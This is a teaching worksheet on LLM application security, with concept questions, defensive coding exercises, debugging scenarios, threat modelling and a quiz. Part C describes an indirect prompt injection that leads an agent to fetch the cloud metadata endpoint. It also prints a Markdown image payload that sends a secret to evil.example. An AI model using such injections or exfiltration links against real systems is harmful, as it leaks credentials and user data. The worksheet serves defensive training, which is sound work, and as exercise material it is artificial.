# 01 - LLM Security & Responsible AI: Worksheet

Setup: Python 3.12+ (no external packages required). Reference code: [solutions_code.py](solutions_code.py). Attempt every section before opening [solutions.md](solutions.md).

## Part A: Concepts
1. What is the difference between **direct** and **indirect** prompt injection?
2. Why is passing LLM output directly to `cursor.execute(f"SELECT ... {llm_sql}")` or `subprocess.run(cmd, shell=True)` an **Insecure Output Handling** vulnerability?
3. Explain **SSRF** in an AI web-fetch tool and which IP ranges/schemes must be blocked.
4. Why are `.pkl` / `.pt` PyTorch checkpoint files dangerous from untrusted sources compared to `.safetensors`?
5. Why does GDPR "Right to Erasure" affect your **vector database** and **semantic cache**, not just Postgres?

## Part B: Coding & Defensive Checks
1. Implement `is_safe_public_https_url(url)` blocking non-`https` schemes, `localhost`, `127.0.0.1`, `169.254.169.254` (cloud metadata), and RFC1918 private IPs (`10.x`, `172.16-31.x`, `192.168.x`).
2. Implement `filter_authorized_docs(docs, caller_tenant_id)` ensuring cross-tenant docs are never returned even if requested.
3. Implement `redact_for_audit_log(text)` removing `sk-...` keys, `Bearer ...` tokens, and emails.

## Part C: Debug these
1. Your RAG endpoint accepts `{"question": "...", "tenant_id": "acme"}` from the request JSON without verifying the JWT's `tenant_id`. What is the vulnerability?
2. Your agent's `fetch_url` tool allows any `http://` URL; an indirect injection inside a PDF tricks the agent into fetching `http://169.254.169.254/latest/meta-data/`. What happened?
3. Your app renders LLM Markdown directly in the browser, and an injected doc outputs `![x](https://evil.example/log?secret=...)`. How can data exfiltrate even without JavaScript execution?

## Part D: Design
Write a concise STRIDE threat model for an enterprise Document Intelligence RAG + Agent platform:
- Assets & trust boundaries
- Mitigations for Spoofing, Tampering, Information Disclosure, Denial of Service (Wallet), and Elevation of Privilege

## Part E: Quick quiz
1. Safe weight format that avoids Python `pickle` code execution?
2. Cloud metadata IP commonly targeted by SSRF attacks?
3. Should `tenant_id` come from the JWT/API-key auth context or from the LLM?
4. Name two tools for scanning leaked secrets or container CVEs.
5. Term for exhausting an LLM budget via loops or oversized prompts?
